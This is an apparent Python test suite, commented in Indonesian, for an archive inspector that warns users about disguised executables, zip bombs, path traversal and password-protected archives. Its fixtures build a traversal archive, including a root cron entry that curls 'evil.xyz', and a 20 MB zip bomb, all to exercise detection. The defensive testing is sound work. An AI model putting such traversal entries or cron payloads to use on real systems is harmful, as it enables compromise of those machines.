#!/usr/bin/env python3
"""
Uji pemeriksa arsip. Murni lokal — tidak butuh jaringan maupun API key.

Kenapa suite ini dipecah seperti ini
------------------------------------

Sama seperti rantai redirect, sinyal arsip punya dua cara gagal:

  1. TERLALU LONGGAR  -> "Undangan Pernikahan.zip" berisi `.apk` lolos, dan
                         justru itulah serangan yang paling sering menimpa
                         pengguna kita.
  2. TERLALU KETAT    -> arsip foto liburan atau tugas sekolah ikut dicurigai.
                         Korban yang pernah kena peringatan palsu akan
                         mengabaikan peringatan yang benar.

Bagian A-D menguji KEDUA sisi. Bagian E menguji hal yang khas modul ini dan
tidak dimiliki modul lain: **arsip yang dibuat untuk merusak pemeriksa** —
zip bomb dan path traversal. Bagian F memastikan tiga keadaan tetap utuh.
"""

import io
import os
import sys
import tarfile
import tempfile
import zipfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")

from scripts import archive_inspector as ai

LULUS = []
GAGAL = []
DILEWATI = []


def uji(nama, syarat, detail=""):
    if syarat:
        LULUS.append(nama)
        print(f"  [ok] {nama}")
    else:
        GAGAL.append(nama)
        print(f"  [GAGAL] {nama}" + (f" — {detail}" if detail else ""))


def lewati(nama, alasan):
    DILEWATI.append(nama)
    print(f"  [--] {nama} — DILEWATI: {alasan}")


_TMP = []


def buat_zip(nama, isi, enkripsi=None):
    """Bikin file ZIP di folder sementara. `isi` = {nama_entri: bytes}."""
    d = tempfile.mkdtemp(prefix="sentinel_arsip_")
    _TMP.append(d)
    p = os.path.join(d, nama)
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        for n, b in isi.items():
            z.writestr(n, b)
    return p


def png_ukuran(n_byte):
    """
    Byte yang TERKOMPRESI dengan buruk, meniru PNG sungguhan.

    ⚠️  Ini penting untuk uji, bukan sekadar detail.

    Versi pertama uji ini memakai `b"\\x89PNG" + b"x" * 5000` — byte `x` yang
    berulang, dan itu terkompresi ribuan kali. Arsip "Foto Liburan.zip" yang
    sah punya rasio kompresi 1268:1, melewati ambang zip bomb, dan **setiap
    arsip foto dilaporkan sebagai alat serangan.**

    Data acak berkompresi ~1:1, persis seperti foto sungguhan. Uji harus
    memakai data yang mirip dengan berkas asli; kalau tidak, yang diuji
    bukanlah modulnya melainkan ketidaktelitian ujinya sendiri.
    """
    import hashlib

    keluar = bytearray()
    i = 0
    while len(keluar) < n_byte:
        keluar.extend(hashlib.sha256(f"benih-{i}".encode()).digest())
        i += 1
    return bytes(keluar[:n_byte])


# --- A. Arsip berbahaya HARUS terdeteksi ---------------------------------

def uji_harus_terdeteksi():
    print("\nA. Arsip berbahaya — HARUS terdeteksi")

    kasus = [
        # Ini vektor yang paling khas untuk pengguna kita: nama file yang
        # meyakinkan, isi yang tidak masuk akal.
        ("Undangan Pernikahan.zip",
         {"Undangan Pernikahan.pdf": b"%PDF-1.4\n" + b"x" * 500,
          "Undangan.apk": b"PK\x03\x04" + b"\x41" * 500},
         "undangan pernikahan", ".apk"),
        ("Daftar Nilai Siswa.zip",
         {"Daftar Nilai.xlsx": b"PK\x03\x04" + b"x" * 500,
          "Daftar Nilai.exe": b"MZ" + b"\x41" * 500},
         "daftar nilai", ".exe"),
        ("Surat Undangan Rapat.zip",
         {"Surat.docx": b"PK\x03\x04" + b"x" * 500,
          "Surat.scr": b"MZ" + b"\x41" * 500},
         "surat undangan", ".scr"),
    ]
    for nama_arsip, isi, konteks, harus_ada in kasus:
        p = buat_zip(nama_arsip, isi)
        h = ai.periksa_arsip(p)
        s = ai.sinyal_arsip(h, konteks)
        gabung = " ".join(s)
        uji(f"{nama_arsip} -> ada sinyal", bool(s),
            "TIDAK ADA sinyal — arsip berbahaya lolos")
        uji(f"{nama_arsip} -> menyebut {harus_ada}", harus_ada in gabung,
            f"tidak menyebut {harus_ada}; dapat: {s}")
        uji(f"{nama_arsip} -> menyebut konteks pesannya", konteks in gabung,
            f"tidak mengaitkan dengan konteks pesan; dapat: {s}")

    # Kombinasi dokumen + program adalah polanya, bukan sekadar adanya .exe.
    p = buat_zip("Campur.zip", {
        "Foto.jpg": png_ukuran(3000),
        "Installer.msi": b"MZ" + b"\x41" * 500,
    })
    s = ai.sinyal_arsip(ai.periksa_arsip(p), "kiriman")
    uji("dokumen + program -> ada sinyal penyamaran",
        any("menyamarkan" in x for x in s), f"dapat {s}")


# --- B. Arsip wajar TIDAK boleh dicurigai ---------------------------------

def uji_tidak_boleh_dicurigai():
    print("\nB. Arsip wajar — TIDAK boleh dicurigai")
    # Ini penjaga false positive yang paling penting. Arsip foto dan tugas
    # sekolah itu kiriman paling umum dari pengguna kita.

    kasus = [
        ("Foto Liburan.zip", {
            "IMG_001.jpg": png_ukuran(20000),
            "IMG_002.jpg": png_ukuran(20000),
            "IMG_003.png": png_ukuran(20000),
        }),
        ("Materi Pelajaran.zip", {
            "Bab 1.pdf": b"%PDF-1.4\n" + png_ukuran(3000),
            "Bab 2.pdf": b"%PDF-1.4\n" + png_ukuran(3000),
        }),
        ("Tugas Sekolah.zip", {
            "Laporan.docx": b"PK\x03\x04" + png_ukuran(3000),
            "Data.xlsx": b"PK\x03\x04" + png_ukuran(3000),
        }),
        ("Backup Foto.zip", {
            "IMG_A.jpeg": png_ukuran(15000),
            "IMG_B.jpeg": png_ukuran(15000),
        }),
    ]
    for nama_arsip, isi in kasus:
        p = buat_zip(nama_arsip, isi)
        s = ai.sinyal_arsip(ai.periksa_arsip(p), "kiriman")
        uji(f"{nama_arsip} -> TIDAK ada sinyal", s == [],
            f"dapat {s} — FALSE POSITIVE, ini yang merusak kepercayaan korban")

    # Arsip KOSONG juga bukan sinyal: itu kiriman yang gagal, bukan serangan.
    p = buat_zip("kosong.zip", {})
    s = ai.sinyal_arsip(ai.periksa_arsip(p), "kiriman")
    uji("arsip kosong -> tidak ada sinyal", s == [], f"dapat {s}")

    # Arsip berisi arsip lain: wajar (hasil kompresi ganda). Sinyalnya harus
    # menyebut fakta, bukan menuduh.
    p = buat_zip("hasil-kompres.zip", {"data.zip": b"PK\x03\x04" + png_ukuran(2000)})
    s = ai.sinyal_arsip(ai.periksa_arsip(p), "kiriman")
    uji("arsip berisi arsip -> sinyalnya menyebut fakta, bukan tuduhan",
        all("menyembunyikan isi sebenarnya" in x or "arsip lain" in x for x in s),
        f"dapat {s}")


# --- C. Arsip terenkripsi -------------------------------------------------

def uji_terenkripsi():
    print("\nC. Arsip terenkripsi")
    # Banyak malware dikirim sebagai arsip berpassword dengan passwordnya di
    # badan pesan. Ini SENGAJA tidak dibuka — tapi harus DILAPORKAN, bukan
    # diabaikan diam-diam.
    #
    # Membuat ZIP terenkripsi butuh pustaka tambahan; kalau tidak ada, uji
    # dilewati dengan jujur, bukan dipalsukan lulus.
    try:
        import pyzipper  # noqa: F401
    except ImportError:
        lewati("arsip terenkripsi", "pyzipper tidak terpasang (bukan dependensi proyek)")
        return

    d = tempfile.mkdtemp(prefix="sentinel_arsip_")
    _TMP.append(d)
    p = os.path.join(d, "PENTING.zip")
    with pyzipper.AESZipFile(p, "w", compression=pyzipper.ZIP_DEFLATED,
                             encryption=pyzipper.WZ_AES) as z:
        z.setpassword(b"rahasia123")
        z.writestr("dokumen.pdf", b"%PDF-1.4\n" + b"x" * 500)

    h = ai.periksa_arsip(p)
    uji("arsip terenkripsi -> ok=True (terbaca, tidak crash)", h.get("ok") is True,
        f"dapat {h}")
    s = ai.sinyal_arsip(h, "kiriman")
    uji("arsip terenkripsi -> ada sinyal kata sandi",
        any("kata sandi" in x for x in s), f"dapat {s}")


# --- D. Format lain -------------------------------------------------------

def uji_format_lain():
    print("\nD. Format lain (tar/tgz)")

    def buat_tar(nama, isi, mode="w"):
        d = tempfile.mkdtemp(prefix="sentinel_arsip_")
        _TMP.append(d)
        p = os.path.join(d, nama)
        with tarfile.open(p, mode) as t:
            for n, b in isi.items():
                info = tarfile.TarInfo(n)
                info.size = len(b)
                t.addfile(info, io.BytesIO(b))
        return p

    p = buat_tar("kiriman.tar", {"Surat.pdf": b"%PDF-1.4\n" + b"x" * 300,
                                 "Surat.apk": b"PK\x03\x04" + b"\x41" * 300})
    s = ai.sinyal_arsip(ai.periksa_arsip(p), "surat")
    uji("tar berisi .apk -> terdeteksi", any(".apk" in x for x in s), f"dapat {s}")

    p = buat_tar("materi.tar", {"Bab.pdf": b"%PDF-1.4\n" + png_ukuran(3000)})
    s = ai.sinyal_arsip(ai.periksa_arsip(p), "materi")
    uji("tar berisi dokumen -> tidak ada sinyal", s == [], f"dapat {s}")

    # tar.gz
    p = buat_tar("kiriman.tar.gz", {"Surat.apk": b"PK\x03\x04" + b"\x41" * 300}, mode="w:gz")
    h = ai.periksa_arsip(p)
    uji("tar.gz berisi .apk -> terdeteksi",
        any(".apk" in x for x in ai.sinyal_arsip(h, "surat")), f"dapat {h}")


# --- E. Arsip yang dibuat untuk merusak pemeriksa ------------------------

def uji_serangan_ke_pemeriksa():
    print("\nE. Arsip yang menyerang PEMERIKSA (khas modul ini)")

    # --- E.1 Zip bomb ---
    # Rasio ekstrem: 20 MB nol terkompresi jadi beberapa KB. Ini bukan
    # serangan ke korban, melainkan ke SENTINEL: kalau dibuka, memori habis.
    d = tempfile.mkdtemp(prefix="sentinel_arsip_")
    _TMP.append(d)
    p = os.path.join(d, "bomb.zip")
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("besar.bin", b"\x00" * (20 * 1024 * 1024))
    h = ai.periksa_arsip(p)
    uji("zip bomb -> terdeteksi, tidak dibuka",
        bool(h.get("bomb")), f"tidak terdeteksi; entri: {len(h.get('entri', []))}")
    uji("zip bomb -> ada sinyal", any("meledak" in x for x in ai.sinyal_arsip(h)),
        f"dapat {ai.sinyal_arsip(h)}")

    # --- E.2 Path traversal ---
    p = buat_zip("traversal.zip", {
        "../../etc/passwd": b"root:x:0:0",
        "/etc/cron.d/evil": b"* * * * * root curl evil.xyz",
        "C:\\Windows\\System32\\evil.dll": b"MZ",
        "normal.txt": b"halo",
    })
    h = ai.periksa_arsip(p)
    uji("entri traversal ditolak", len(h.get("ditolak", [])) == 3,
        f"ditolak: {h.get('ditolak')}")
    uji("entri normal tetap dibaca",
        any(e["nama"] == "normal.txt" for e in h.get("entri", [])),
        f"entri: {[e['nama'] for e in h.get('entri', [])]}")
    uji("path traversal -> ada sinyal",
        any("keluar dari folder" in x for x in ai.sinyal_arsip(h)),
        f"dapat {ai.sinyal_arsip(h)}")

    # --- E.3 Arsip dengan terlalu banyak entri ---
    # Bukan berbahaya, tapi bisa dipakai memperlambat pemeriksa.
    p = buat_zip("banyak.zip", {f"f{i}.txt": b"x" for i in range(300)})
    h = ai.periksa_arsip(p)
    uji("300 entri -> dibatasi", len(h.get("entri", [])) <= ai.BATAS_ENTRI,
        f"diproses {len(h.get('entri', []))} entri")
    uji("300 entri -> pemotongan dilaporkan", bool(h.get("catatan_batas")),
        "pelanggaran batas tidak dilaporkan")


# --- F. Tiga keadaan tetap utuh ------------------------------------------

def uji_tiga_keadaan():
    print("\nF. Tiga keadaan: tidak bisa diperiksa BUKAN aman")
    # Kelas bug yang sudah berulang di proyek ini. Di sini ia berbentuk:
    # arsip yang gagal dibaca akan tampak persis seperti arsip kosong, dan
    # arsip kosong berarti "tidak ada sinyal" = aman.

    # Tak didukung -> ok=False, dan TIDAK dianggap bersih.
    h = ai.periksa_arsip("bukan-arsip.txt")
    uji("format tak didukung -> ok=False", h.get("ok") is False, f"dapat {h}")
    uji("format tak didukung -> tidak ada sinyal (bukan peringatan palsu)",
        ai.sinyal_arsip(h) == [], f"dapat {ai.sinyal_arsip(h)}")

    # Tidak ada -> ok=False.
    h = ai.periksa_arsip("/tidak/ada/berkas.zip")
    uji("berkas tidak ada -> ok=False", h.get("ok") is False, f"dapat {h}")

    # Rusak -> ok=False, BUKAN lempar.
    d = tempfile.mkdtemp(prefix="sentinel_arsip_")
    _TMP.append(d)
    p = os.path.join(d, "rusak.zip")
    with open(p, "wb") as f:
        f.write(b"PK\x03\x04 ini bukan zip sungguhan" + b"\x00" * 200)
    h = ai.periksa_arsip(p)
    uji("zip rusak -> ok=False, tidak melempar", h.get("ok") is False, f"dapat {h}")

    # Kuncinya: pemeriksa HARUS bisa membedakan "diperiksa, kosong" dari
    # "tidak diperiksa". Kalau tidak, tidak ada cara melaporkan kegagalan.
    p = buat_zip("kosong.zip", {})
    h_kosong = ai.periksa_arsip(p)
    h_gagal = ai.periksa_arsip("/tidak/ada/berkas.zip")
    uji("'diperiksa, kosong' != 'tidak diperiksa'",
        h_kosong.get("ok") is True and h_gagal.get("ok") is False,
        "kedua keadaan tidak bisa dibedakan — inilah bug tiga-keadaan")

    # `.rar` / `.7z` tanpa pustaka: lapor jujur, jangan pura-pura bersih.
    for ext in (".rar", ".7z"):
        p = os.path.join(d, "x" + ext)
        with open(p, "wb") as f:
            f.write(b"bukan arsip sungguhan")
        h = ai.periksa_arsip(p)
        if h.get("ok"):
            lewati(f"{ext} tanpa pustaka", "pustaka tersedia di lingkungan ini")
        else:
            uji(f"{ext} tanpa pustaka -> ok=False dengan alasan jelas",
                isinstance(h.get("error"), str) and len(h["error"]) > 5,
                f"dapat {h}")


# --- G. Ketahanan masukan aneh -------------------------------------------

def uji_tahan():
    print("\nG. Ketahanan masukan aneh")
    d = tempfile.mkdtemp(prefix="sentinel_arsip_")
    _TMP.append(d)
    os.mkdir(os.path.join(d, "folder.zip"))
    aneh = [
        "",
        None,
        "   ",
        "/tidak/ada.zip",
        os.path.join(d, "folder.zip"),   # direktori, bukan berkas
        "C:\\folder\\tanpa\\berkas.zip",
    ]
    for a in aneh:
        try:
            h = ai.periksa_arsip(a)
            uji(f"tidak melempar: {str(a)[:40] or '(kosong)'}", isinstance(h, dict),
                f"dapat {type(h).__name__}")
            # Hasil aneh pun harus aman dipakai sinyal_arsip.
            ai.sinyal_arsip(h)
        except Exception as e:
            uji(f"tidak melempar: {str(a)[:40] or '(kosong)'}", False,
                f"{type(e).__name__}: {e}")

    # sinyal_arsip harus tahan masukan yang bukan hasil periksa_arsip.
    for aneh2 in ({}, None, {"ok": True}, {"ok": True, "entri": None},
                  {"ok": True, "entri": [{"nama": None}]}):
        try:
            r = ai.sinyal_arsip(aneh2)
            uji(f"sinyal_arsip tahan: {str(aneh2)[:40]}", isinstance(r, list),
                f"dapat {type(r).__name__}")
        except Exception as e:
            uji(f"sinyal_arsip tahan: {str(aneh2)[:40]}", False,
                f"{type(e).__name__}: {e}")


# --- H. Kalimatnya untuk korban, bukan untuk operator --------------------

def uji_bahasa_korban():
    print("\nH. Kalimat sinyal bisa dimengerti korban non-teknis")
    # Ini bagian inti nilai modul ini. "arsip berisi 1 executable" tidak
    # menolong siapa pun; yang menolong adalah KENAPA itu tidak masuk akal.
    p = buat_zip("Undangan Pernikahan.zip", {
        "Undangan.pdf": b"%PDF-1.4\n" + b"x" * 300,
        "Undangan.apk": b"PK\x03\x04" + b"\x41" * 300,
    })
    s = ai.sinyal_arsip(ai.periksa_arsip(p), "undangan pernikahan")
    gabung = " ".join(s)

    uji("menyebut nama berkas yang bisa dicocokkan korban",
        "Undangan.apk" in gabung, f"dapat {s}")
    uji("menjelaskan JENIS berkasnya, bukan hanya ekstensinya",
        "aplikasi Android" in gabung, f"dapat {s}")
    uji("mengaitkan dengan konteks pesan",
        "undangan pernikahan" in gabung, f"dapat {s}")
    uji("tidak memakai istilah teknis yang membingungkan korban",
        not any(t in gabung.lower() for t in
                ["hash", "sha256", "eksploit", "payload", "entropy", "byte"]),
        f"ada istilah teknis: {s}")


def main():
    print("=" * 68)
    print("UJI PEMERIKSA ARSIP")
    print("=" * 68)

    uji_harus_terdeteksi()
    uji_tidak_boleh_dicurigai()
    uji_terenkripsi()
    uji_format_lain()
    uji_serangan_ke_pemeriksa()
    uji_tiga_keadaan()
    uji_tahan()
    uji_bahasa_korban()

    # Bersihkan folder sementara. Kalau tidak, tiap kali uji dijalankan
    # meninggalkan puluhan MB (termasuk zip bomb buatan) di folder temp.
    import shutil
    for d in _TMP:
        shutil.rmtree(d, ignore_errors=True)

    print("\n" + "=" * 68)
    if GAGAL:
        print(f"HASIL: {len(GAGAL)} GAGAL, {len(LULUS)} lulus, {len(DILEWATI)} dilewati")
        print("=" * 68)
        for n in GAGAL:
            print(f"  - {n}")
        return 1
    extra = f", {len(DILEWATI)} dilewati" if DILEWATI else ""
    print(f"HASIL: SEMUA {len(LULUS)} UJI LULUS{extra}")
    print("=" * 68)
    return 0


if __name__ == "__main__":
    sys.exit(main())
